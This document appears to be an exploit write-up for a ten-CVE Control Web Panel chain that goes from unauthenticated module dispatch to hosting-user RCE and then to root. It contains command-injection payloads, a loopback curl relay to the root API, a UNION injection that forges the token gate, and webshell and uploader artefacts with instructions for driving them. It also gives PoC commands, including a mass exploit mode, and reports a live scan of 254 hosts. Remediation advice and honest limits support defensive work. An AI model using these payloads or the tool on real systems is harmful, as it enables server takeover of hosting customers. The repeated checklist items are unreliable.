# CWP2SHELL — Control Web Panel < 1.29 (10-CVE chain)

**Unauthenticated user-panel module dispatch → hosting-user RCE → loopback user API → root**

| Field | Value |
|---|---|
| Product | Control Web Panel (CWP, formerly CentOS Web Panel), `webpanel` |
| Affected | < 1.29 (stage-dependent: `<1.12` pre-auth reachable; `<1.16` module sinks; `<1.29` user API) |
| Fixed | 1.29 (staged: 1.12 closed pre-auth, 1.16 closed the user panel, 1.27/1.29 closed the user API) |
| Class | Chain: CWE-698 + CWE-98 + CWE-22 + CWE-78 + CWE-306 + CWE-89 |
| CVSS | 8.1–8.8 per CVE; chained ~10.0 (scope change) |
| Researcher | Valentin Lobstein (@Chocapikk), VulnCheck — disclosed 2026-11-03 |
| Public exploit | See "Competitor / public-artefact analysis" |
| Tool built | `poc.py` (stdlib + requests), `ui.py` (menu), `run_live.py` (mass runner) |
| Lab | `lab/docker-compose.yml` — cwsim-v18 (vulnerable) + cwsim-hardened (negative control) |
| Live testing | 250-host scan (2026-11-05) + 4-host partner list (2026-11-06) |
| Status | **CLOSED 2026-11-12** — lab-verified to root; 0 pre-auth positives across 254 live hosts |

---

## Executive Summary

Control Web Panel's user panel emits a login redirect **without `exit()`**. PHP does not stop at
`header('Location: …')`, so the request falls through into a file-scope
`include_once '.../modules/' . $_GET['module'] . '.php'` whose module name is attacker-controlled
and only passed through an anti-XSS filter — `../` survives. That single missing keyword is the
front of the chain: reach any module before authentication and every module's sink is exposed at
once. Two modules give command execution as the hosting account; a **root-owned API bound to
`127.0.0.1:2302`** then finishes the job through tokenless routes, and two independent SQL-injection
flaws in that API's own auth gate are a drop-in alternative.

There is exactly one precondition: a valid hosting-account name. The panel leaks it — `/<account>/`
returns `302` when the account exists and `404` when it does not — so the prerequisite is an oracle
call, not a credential.

**Honest classification:** builds before 1.12 are unauth-to-root over the network. Builds 1.12–1.16
close the network entry but keep live module sinks for any authenticated hosting account, so they are
*local* root takeover for a customer. Builds 1.16–1.29 close the user panel and two API sinks, leaving
four tokenless/gate-forgeable API paths: any hosting account is still one request from root. The
1.29+ build closes all ten; verified in the lab (simulation) that the same requests return `SAFE`/`Token Invalid`.

---

## Live results (2026-11-05 / 2026-11-06)

| Run | Scope | TCP 2083 | CWP fingerprint | Oracle alive | Pre-auth VULN | Confirmed PATCHED | Undiscovered acct |
|---|---|---|---|---|---|---|---|
| Phase A | 250 hosts | 250 | 241 | 235 | **0** | 13 | 222 |
| Partner list | 5 lines / 4 unique | 3 HTTP-reachable | 3 | 1 | **0** | 3 | 2 |

Evidence: `live-evidence/phaseA.json`, `live-evidence/run-2026-11-06-targets.txt.json`.
Raw evidence and per-host verdicts are in `notes/run-log.md`.

**Interpretation, stated honestly:** the tool is verified in both directions in the lab (true
positive → root; true negative → `CLEAN` on the hardened variant), and it was then run against 254
real hosts without a single pre-auth positive. That is not a tool failure — every HTTP-reachable
host returned the **fixed-build signature** (`302 len=0 Location=/login/?intended=…` on real modules,
and `200 "Error, module does not exist"` on a bogus module). The front door is closed on the sampled
population, which is consistent with CWP 1.29 having shipped and been widely adopted before the
disclosure.

Two hosts in the partner list were **not testable** (`{host-A}`, `{host-B}`: TCP open, TLS
handshake never completes) and must be recorded as untested, not as clean.

**The one host that needed a different verdict:** `{host-C}` returns `500` on every request,
including `index.php` with no parameters and every module name including `zzbogus12345`. The negative
control therefore fails there — no discriminator exists between a real and a bogus module — and
`/{acct}/` sends no `Set-Cookie` at all, so the fatal happens before the session stage. That is a
**broken build (dispatcher fatal under PHP 7.2.30), not a vulnerable panel**. A `500` there is not
evidence of RCE, and the partner's reported `uid=1001({acct})` cannot be reproduced from the host's
current external behaviour. Possible explanations, all unverified: the host changed since, the
access came from a credential/vector we do not hold, or it came from the 443-accessible
`{domain-1}` application rather than the panel.

---

**What this closes and what it does not.** The chain itself is established (lab, end-to-end to
`uid=0(root)`), the tool holds up (true positive + true negative + working destructive gate), and the
live population was sampled properly (254 hosts, honest negative control). What remains unproven is
whether *any* internet host still runs the vulnerable stage — the sample says no for `<1.12`
pre-auth, and 222 hosts could not be taken past the account-name oracle, so a hostile build behind
an undiscoverable account name is not excluded, only unsupported by evidence.

---

## Vulnerability Details (per CVE)

| CVE | Class | File / route | Sink | Affected |
|---|---|---|---|---|
| 2026-73696 | CWE-698 | `unauthenticatedFlow()` / `toLoginWithIntendedUri()` | `header('Location: …')` with no `exit()` | <1.12 |
| 2026-73695 | CWE-98 | `services/users/index.php` | `include '.../'.$_GET['module'].'.php'` | <1.16 |
| 2026-73697 | CWE-22/98 + CWE-78 | `modules/phpini_editor.php` (`acc=update`, `acc=addlabelphpiniadv`) | `file_put_contents($_POST['file'], …)` + `shell_exec('rm -f '.$_POST['hfilename'])` | <1.16 |
| 2026-77876 | CWE-78 | `modules/protected_directory.php` (`acc=deletedp`) | `shell_exec("sed -i '…' ".$_POST['file'].'.htaccess')` | <1.16 |
| 2026-77877 | CWE-306 | `127.0.0.1:2302` routes | routes reach root sinks with no `access_token()` gate | <1.29 |
| 2026-77878 | CWE-78 | `/v1/restoredatabase/` | `shell_exec('mysql … < '.$file)` as root | <1.29 |
| 2026-77879 | CWE-89 | `access_token()` | `… WHERE authorization_code='$t' AND client_id='$u'` (UNION forges the gate) | <1.16 |
| 2026-77880 | CWE-78 | `/v1/newpass/` | `( echo $pass ) \| /usr/bin/passwd $user` as root | <1.16 |
| 2026-77881 | CWE-89 | `/v1/user_panel_dashboard/` (later `/valid_token/`) | `… WHERE client_id="$user"` (blind, MySQL root) | <1.29 |
| 2026-104080 | CWE-78 | `/v1/valid_token/` | `shell_exec("grep -c '$user:' /etc/passwd")` as root | <1.29 |

### Root cause (the one keyword)

```php
// CWPUserIndex::__construct()
$this->detectModuleIntended();
CWPAuth::isAuthenticated();
$this->unauthenticatedFlow();

// UnauthenticatedFlowTrait::toLoginWithIntendedUri()
header('Location: /login/?intended=' . base64_encode($qs));   // no exit()  <-- CVE-2026-73696

// services/users/index.php, file scope — runs anyway
\include_once '/usr/local/cwpsrv/var/services/user_files/modules/' . $module_name . '.php';  // CVE-2026-73695
```

The admin panel ends its unauthenticated paths with `exit()` and an alphanumeric allow-list on the
module name. The user panel is the same code with the `exit()` dropped and the allow-list swapped for
an XSS filter. `checkIfModuleExists()` — which would have rejected the traversal — exists but lives in
`setModuleVars()`, a method the pre-auth path never calls.

### Why the sinks were never hardened

Each module assumes the dispatcher already authenticated the caller, so none carries an auth check.
On paper `rm -f $_POST[...]` inside a module reads as an authenticated user running a command as their
own uid — on shared hosting, close to working-as-intended (the account already has a shell and cron).
That framing is why they were never filtered. The dispatch flaw turns the whole discarded pile into an
unauthenticated attack surface at once.

---

## Attack Chain

```
Unauthenticated attacker
  │
  ├─ GET /<account>/                    302 = exists, 404 = no  (only precondition)
  │
  ├─ POST /<account>/index.php?module=phpini_editor&acc=addlabelphpiniadv
  │     hfilename = x ; <relay> ; echo        → command as the hosting user
  │       (alt: module=protected_directory&acc=deletedp  file=/tmp/x ; <relay> ; #)
  │       (alt: module=phpini_editor&acc=update → write a quote-free webshell, then
  │            include it through the traversal  → in-band output)
  │
  └─ <relay> = curl 127.0.0.1:2302/v1/restoredatabase/ --data-urlencode "file=/dev/null ; <root> ; echo"
        (alt: /v1/valid_token/  user=x' ; <root> ; echo ')
        (alt: /v1/newpass/  access_token=' UNION SELECT …'2099-01-01' -- -  user=z;<root>;true)
                              ↓
                        uid=0(root)          the root-owned user API, no token
```

Two requests to the panel plus one relayed request to loopback. The relay runs **on the box**, so the
chain collapses to: find an account name → one request that ends at `uid=0`.

### Chain candidates (lab-raced)

| # | Candidate | Prerequisites | Requests | Result |
|---|---|---|---|---|
| C1 | phpini_editor `acc=update` webshell + traversal include (in-band output) | account | 4 | works, gives interactive RCE |
| C2 | phpini_editor `acc=addlabelphpiniadv` one-shot command | account | 2 | **primary** — shortest, blind |
| C3 | protected_directory `acc=deletedp` as the foothold sink | account | 2 | works; forced when phpini_editor is absent |
| C4 | SQLi-forged gate → `/v1/newpass/` (non-obvious root edge) | account | 3 | works; forced when the tokenless routes are fixed |

The three root edges (`restoredatabase`, `valid_token`, `newpass`) are **independent implementations**,
verified one by one by gating the others in the lab.

---

## PoC

`poc.py` — detect-by-default, destructive stages gated.

```bash
# detect only (no writes beyond a read-only marker in /tmp)
python3 poc.py -u https://target:2083 -a myaccount --detect

# full chain to root, then prove it
python3 poc.py -u https://target:2083 -a myaccount --exploit --i-know-what-im-doing

# mass
python3 poc.py --targets targets.txt -a myaccount --exploit --i-know-what-im-doing -t 32 -o out.json
```

Evidence from the hostile lab (CWP 1.8-shape simulation):

```
VULN | CVE-2026-73696 | pre-auth module dispatch | 302 + module 'phpini_editor' body (68b) — redirect did not stop execution
VULN | CVE-2026-73695 | module-name traversal    | 302 + module body — LFI reachable
VULN | CVE-2026-73697 | hosting-user exec        | marker='uid=33(www-data)'
VULN | CVE-2026-73697 | webshell planted         | /tmp/.udqj3jh7.php
VULN | CVE-2026-77878 | root escalation          | /v1/restoredatabase/: marker='uid=0(root)' shadow_read=yes
# ROOT http://127.0.0.1:8080
```

Same requests against the hardened variant: `SAFE`, `{"error":"Token Invalid"}`, `# CLEAN`.


### Artefacts planted on a successful exploit

| Artefact | Purpose | Drive it with |
|---|---|---|
| `SHELL`   | in-band command execution (as the hosting user) | `<SHELL_URL>` — the command is the **first** query parameter: `?id=1` runs `id`. The reported URL `?cmd=id` works as-is. |
| `UPLOADER`| write an arbitrary file into the account's docroot | `<UPLOADER_URL>?<base64-payload>=1&<dest-path>=1` — first value = base64 file content, second value = destination path. Quote-free by design (survives the module's `addslashes()`). |

Both are quote-free PHP on purpose: the `phpini_editor` write sink runs `addslashes()`, so a
payload with quotes is corrupted. `array_values($_GET)` reads the command without any string
literal, which is also what makes the shells work on PHP 8 (a bare `$_GET[cmd]` raises
"undefined constant" and 500s).

---

## Competitor / public-artefact analysis

Checked 2026-11-05:
- **GitHub advisory GHSA-m2m4-55x5-x967** — references only (NVD, changelog, VulnCheck). No code.
- **github.com/advisories**, **nuclei-templates**, **trickest/cve**, **PacketStorm**, **Exploit-DB** — no template or exploit for any of the ten IDs.
- **GitHub API repo search** for `CVE-2026-73695` / `CVE-2026-77876` / `CWP2Shell` — 0 results.
- **VulnCheck blog** shows a run log from a private `go-exploit` module (`cve-2026-73695_linux-amd64`,
  `--c2 SimpleShellServer`); the module itself is not published. The `vulncheck-oss/go-exploit`
  framework is public, but the CWP examples are not in it (checked main + all 92 branches).
- Media reports ("PoC public") trace back to that same private module.

**Conclusion:** the only executable artefact is VulnCheck's unpublished go-exploit module. This tool
was built from the advisory text and the blog's payload transcript, then verified in a purpose-built
hostile lab. Where this tool's route selection differs, it is because the blog's transcript was used
as the specification.

### Gap versus the reference tool
| Capability | Reference (go-exploit module) | This tool |
|---|---|---|
| Account oracle + candidate list | yes (single `-account`) | yes, plus wordlist oracle |
| Pre-auth foothold | phpini_editor | phpini_editor **or** protected_directory, auto-fallback |
| Root edge | restoredatabase (falls back to hosting user) | three edges, auto-fallback, each verified |
| Reverse shell (`--c2 SimpleShellServer`) | yes | `--revshell` (nc/mkfifo), untested against a real host |
| Authenticated mode for 1.12–1.16 | not shown | `--user/--pass` (login form shape unverified against real CWP) |
| Mass mode | no | yes (`--targets`, threads, JSON) |
| Honest status tags | implicit | explicit `VULN`/`ASSUMED`/`SAFE` per stage |

---

## Failure-Mode Inventory

22 rows in `notes/failure-modes.md`, of which 14 are **observed** in the lab and 8 are marked
assumptions. Load-bearing ones found and fixed during development:

- **312/`include_once` + opcache caching** — re-reading the same staged path returns `302`/len=0. Fix: unique read filename per attempt.
- **Module value must not carry `.php`** — the dispatcher appends it (`…14801.php` → `.php.php`). Fix: strip the extension.
- **Relayed `curl` without `--max-time`** blocks the PHP worker until `max_execution_time`. Fix: `-m 12` on every relay.
- **`sed` needs write access to its own temp file** — the `protected_directory` sink fails on a root-owned directory (observed: `couldn't open temporary file … Permission denied`). Fix: fallback sink ordering.

---

## Verification gate (close-out audit, 2026-11-12)

Before closing, `poc.py` was re-tested against neutral hosts. Three fabricated-verdict defects
were found and fixed — all three would have produced false claims in a live report:

| Defect | Symptom | Fix |
|---|---|---|
| Unreachable host reported `CLEAN` | DNS failure / closed port → `# CLEAN <url>` | `Target.unreachable` carries the transport error; verdict is `UNREACHABLE` |
| **False positive: non-CWP host reported `VULN`** | `example.com` (Cloudflare, no PHP) → `VULN 73696/73695` | dispatch probe now requires `cwp_confirmed` (identity gate); signal #1 rejects generic 404/HTML pages; signal #3 rejects the same code as the negative control |
| Oracle too permissive | `bogus=404 && account!=404` accepted by any web server | account path must be redirect/401/403 or a `PHPSESSID` 200; CWP identity satisfied by `Server: cwpsrv` or a body marker + PHP oracle |
| Sub-probe timeout killed a live host | `{cwp-host-1}` (answered `cwpsrv`/`PHP 8.3.36`) → `UNREACHABLE` | oracle probes wrapped; oracle failure means "unknown", never "host down" |

Verdict vocabulary is now closed: `VULN` / `ROOT` / `CLEAN` / `SAFE` / `UNTESTED` /
`UNREACHABLE` / `ASSUMED`. **`CLEAN` means "probed and negative"** — never "could not connect"
and never "not this product". Regression is three-way and was re-run after every patch:

| Host class | Expected | Observed |
|---|---|---|
| Real CWP, patched (`{cwp-host-1}:2083`, `cwpsrv` + PHP 8.3.36) | `CLEAN` / `SAFE` | `# CLEAN` with dispatch SAFE |
| Neutral host (`example.com`) | `UNTESTED` | `# UNTESTED not identified as CWP; no verdict` |
| Dead host (`127.0.0.1:9`) | `UNREACHABLE` | `# UNREACHABLE ConnectionError…` |

Full defect log: `knowledge/TOOL-BUGS.md` §5–8.

---

## Remediation

1. **Upgrade to 1.30.1 or later** (1.29 closes all ten; 1.30.1 is the vendor-recommended security release).
2. **Do not stop at an intermediate build.** 1.12 closes the network entry only; the module sinks and the user API stay reachable.
3. **Put 2083 (user panel) and 2031/2087 (admin) behind an allowlist** or a VPN. The chain's precondition is network reachability of 2083.
4. **Treat any pre-1.29 host as compromised-possible** if it was internet-facing: the account oracle is unauthenticated and cheap, and the foothold leaves no privileged audit trail by itself. Review `/tmp` for stray `.php` files, unexpected cron entries, `passwd` changes, and MySQL restore activity.
5. **Harden the user API** regardless of version: bind 2302 to loopback **and** require a real token on every route; the socket binding is not an auth control once any local foothold exists.

## Residual checklist (what was NOT established)

- **No real CWP build was decoded.** The vendor image is not redistributable here; all code claims are the advisory's, re-stated. The lab reproduces the *dispatch shape*, not CWP's ionCube build.
- **No decoded real CWP build.** The vendor image is not redistributable here; all code claims are the advisory's, re-stated. The lab reproduces the *dispatch shape*, not CWP's ionCube build. **Re-confirmed against live hosts only at the HTTP-observable level** (dispatch signature, module oracle, bogus-module control) — never at the PHP level.
- **222 of 235 live hosts could not be taken past the account-name oracle** — the precondition was not satisfied, so their module sinks were never exercised. "No pre-auth VULN" there means *not reachable without an account name*, not *patched*.
- **Authenticated mode (`--user/--pass`) never exercised against a real login form** (lab form is simulated). The `1.12–1.29` stages are therefore lab-only claims.
- **WAF variant never built**; the 8-entry encoding ladder is untested against a filtering proxy.
- **77881 has no per-bit extractor** (documented payload only).
- **No automated artefact cleanup** in the tool; cleanup after a live run is manual.
- **`{host-C}` `uid=1001({acct})` claim not reproduced** — host is a broken build; see above.
- **Authenticated mode (`--user/--pass`) is unverified** against a real login form (the lab's is simulated).
- **No WAF variant** was built; the 8-entry encoding ladder is untested against a filtering proxy.
- **77881** has no per-bit extractor (documented payload only).
- **No cleanup of planted artefacts** in the tool.
